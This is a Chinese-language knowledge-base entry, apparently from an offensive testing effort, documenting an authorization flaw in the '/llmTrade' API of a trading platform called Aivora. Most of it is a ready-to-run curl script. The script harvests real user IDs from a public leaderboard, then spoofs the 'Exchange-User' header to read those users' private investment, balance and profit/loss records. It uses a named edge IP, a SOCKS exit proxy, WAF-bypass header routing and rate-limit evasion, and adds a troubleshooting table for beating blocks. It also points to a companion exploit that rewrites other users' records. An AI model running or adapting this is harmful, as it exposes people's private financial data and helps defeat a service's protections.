# Aivora /llmTrade 读面越权：匿名枚举 uid + Exchange-User 自报身份读任意用户私有跟单记录

## 一句话结论
`/llmTrade/user/trade/*` 把客户端自报的 HTTP 头 `Exchange-User: <uid>` 当身份（不需要 token / Cookie / 签名），
且**不校验该 uid 是否存在、不校验记录属主**。匿名访问者可以：
1. 零凭据调公开跟单排行接口拿到一批真实 `userId`；
2. 仅加一个 `Exchange-User` 头，从 `copyTrade/info` 读出该 uid 的**私有跟单记录**：
   `investAmount`（投资额）、`remainingBalance`、`profitAmount/profitRatio`、`lossAmount/lossRatio`、
   `followStartTime/followEndTime`、`status` —— 这些字段在公开排行里完全不出现。

与本模块写面（KB 1037：`copyTrading` 创建、`modify/copyTrade` 按 body.id 跨属主改写）
合并即 **匿名枚举身份 → 读私有记录 → 改记录** 的完整读写链。

## 前置条件
1. **信道**：边缘可达，且必须 `Host: ws.aivora.com` + `X-Forwarded-Host: api.aivora.com`
   （前置代理按 XFH 选上游，只有该组合落到 api 后端）。
   直连源站 IP 会落源站前置 WAF 统一 `429 / 3014B HTML`，**那不是路径不存在**，别据此判负。
2. **头型照 App 抄**：`platform: ANDROID`、随机 `exchange-device-id`（uuid 即可）、`Content-Type: application/json`。
3. **零凭据**：不需要账号、token、Cookie、签名。
4. **限速**：同 IP 连打会触发边缘拒绝/TLS 抖动（curl exit 000），间隔 **≥3.6–3.7s/枪**，配 `--retry 3`。
5. 本机若有全局/TUN 代理，必须显式 `--socks4a/--socks5-hostname` 并清空 `HTTP(S)_PROXY`，
   否则 `--resolve` 被覆盖、请求实际打 CDN，得到假阴性（详见 KB 1025）。

## 复现脚本（bash + curl + jq）
```bash
BASE=https://ws.aivora.com
EDGE=104.166.162.40            # 备选 .40/.42/.44/.183/.185/.187
AC=3                           # 活动 id：本例 acId=3 有 15 名、acId=2 有 10 名
MODEL=4
SOCK=199.102.106.94:4145       # 任一可用 socks4a 出口

H=( -H 'Host: ws.aivora.com'
    -H 'X-Forwarded-Host: api.aivora.com'
    -H 'platform: ANDROID'
    -H "exchange-device-id: $(uuidgen 2>/dev/null || echo $RANDOM$RANDOM$RANDOM)"
    -H 'Content-Type: application/json' )

req() { sleep 4; curl -sS -k --socks4a "$SOCK" \
          --resolve ws.aivora.com:443:"$EDGE" --retry 3 --retry-delay 4 \
          "${H[@]}" "$@"; }

# 0) 载体正控（可选）：确认边缘可达 + XFH 路由成立
req "$BASE/partners/api/code"
# → 200/75B {"msg":"操作成功","code":200,...}

# 1) 匿名枚举真实 uid（本步零身份头）
req -X POST "$BASE/llmTrade/user/trade/position/sort/list" \
    -d "{\"acId\":$AC,\"modelId\":$MODEL,\"pageSize\":100}" \
  | tee /tmp/rank.json | jq -r '.data.items[].userId'
# → 200/2918B，15 个 userId（acId=3）；换 acId=2 再取 10 个，合计 20 个去重 uid

# 2) 逐个自报身份读私有跟单记录
for uid in $(jq -r '.data.items[].userId' /tmp/rank.json | head -5); do
  echo "== uid=$uid"
  req -H "Exchange-User: $uid" \
      "$BASE/llmTrade/user/trade/copyTrade/info?acId=$AC&modelId=$MODEL"
  echo
done
# → 200/398–399B
# {"code":"200","msg":"success","data":{
#    "id":84,"acId":3,"modelId":4,"userId":10002160,
#    "investAmount":<非0>,"remainingBalance":<非0>,
#    "profitAmount":...,"profitRatio":...,
#    "lossAmount":...,"lossRatio":...,
#    "followStartTime":...,"followEndTime":...,
#    "status":"ACTIVE","createTime":1765460162000,"updateTime":...},"succ":true}

# 3) 三态对照（固定判据，务必跑）
# a) 不带身份头 → 缺身份
req "$BASE/llmTrade/user/trade/copyTrade/info?acId=$AC&modelId=$MODEL"
#   → 200/72B {"code":"10000","msg":"benefit.user_not_login"}
# b) 不存在的 uid → 头生效但无记录
req -H "Exchange-User: 999999999" "$BASE/llmTrade/user/trade/copyTrade/info?acId=$AC&modelId=$MODEL"
#   → 200/54B {"code":"200","data":null}
# c) 自控但无记录的真实 uid → 同上（与 b 应同 sha1）
req -H "Exchange-User: <SELF_CONTROLLED_UID>" "$BASE/llmTrade/user/trade/copyTrade/info?acId=$AC&modelId=$MODEL"
```

## 判据
1. **枚举可用**：`position/sort/list` 在零 token/Cookie/签名下返回 `code:"200"` 且 `items[].userId` 为真实 uid。
   公开排行本身合法，价值在于给出可自报的身份池。
2. **读越权成立**：`copyTrade/info` 在只加 `Exchange-User: <他人uid>` 时返回 `data` 对象，
   且 `data.userId` 与自报头一致，并出现 `investAmount / remainingBalance / profitAmount / profitRatio /
   lossAmount / lossRatio / followStartTime / followEndTime / status` 等**公开排行没有**的字段。
3. **排除巧合（三态缺一不可）**：
   - 无头 → `10000 benefit.user_not_login`（证明该接口确实要身份）；
   - 不存在的 uid → `data:null`（证明不是“任何头都给数据”）；
   - 自控无记录 uid → `data:null`（与 ghost 同 sha1，说明 null 是该 filter 下无记录）；
   - 多个不同属主 uid 各自返回**不同 id / 不同 createTime** 的记录（本例 id=84/81/88/116）→ 属主隔离缺失实锤。
4. 重复请求同一 uid 两次，回包 sha1 一致（本例 EU:10002160 → `0ac0137e4353`），说明结果稳定可复现。

## 失败时的常见原因
| 现象 | 原因 | 处理 |
|---|---|---|
| 429 / 3014B HTML + Block-Event-Id | 直连源站 IP，被源站前置 WAF 拒 | 改走 CDN 边缘 IP + `--resolve`，保留 XFH 头 |
| 404 / 548B | 路径未被边缘 nginx 注册/放行 | 核对 `/llmTrade/user/trade/...` 拼写，不要加 `/partners/api` 前缀 |
| `code=10000 benefit.user_not_login` | 漏了 `Exchange-User` 头 | 补头 |
| `code:"200" data:null` | 该 uid 在这个 acId/modelId 下没有记录 | **不要判负**：换 acId（如 2/3）、换 modelId、换页里的其他 uid |
| `code=10095 benefit.aiba_not_join` | 该 uid 未 join 当前活动（多见于写面） | 换已 join 的 uid；活动结束换活动 |
| curl exit 000 / 空响应 | 边缘 TLS 抖动或频控 | 间隔 ≥3.7s，`--retry 3 --retry-delay 4`，换出口 socks |
| `--resolve` 看似不生效 | 本机有全局代理覆盖 | 清空 `HTTP(S)_PROXY ALL_PROXY`，显式 `--socks4a/--socks5-hostname` |
| 返回 HTML/SPA 而非 JSON | XFH 未带上，落到了别的 vhost | 同时带 `Host: ws.aivora.com` 与 `X-Forwarded-Host: api.aivora.com` |

## 影响与边界
- 任意匿名者可批量枚举真实用户身份并读取其**资金相关私有跟单数据**（投入金额、剩余余额、盈亏、跟单起止），
  属资金级信息泄露，且无需任何凭据，可规模化（排行接口本身就是用户池）。
- 与写面（KB 1037）串联后可进一步按 `body.id` 改写他人跟单记录；**非零金额的实际资金划转本轮未验证**，
  不要越级声称“可直接转走资金”。
- `/aiba/inner/*`、`/strategy`、`/model`、`/aiTraderJobHandler` 在同样自报头下为网关 403，后台/inner 面没有裸奔。
- 修复方向：uid 必须取自服务端可验证的 token/session，`Exchange-User` 仅可作为辅助标识且需与 token 绑定；
  `copyTrade/info` 必须按 `(会话 userId, acId, modelId)` 过滤，并对返回字段做属主校验。

## 关联
- 写面：KB **1037** `aivora-llmtrade-exchange-user-header-spoof-idor-write-copytr`
  （`copyTrading` 创建 + `modify/copyTrade` 按 body.id 跨属主改写）。
- 信道/出口方法论：KB **1025**（curl 经 SOCKS 时 `--resolve` 只在 socks5:// 本地 DNS 生效）、
  KB **1029/1030**（源站 429 / CDN 按出口 IP 拉黑判读）。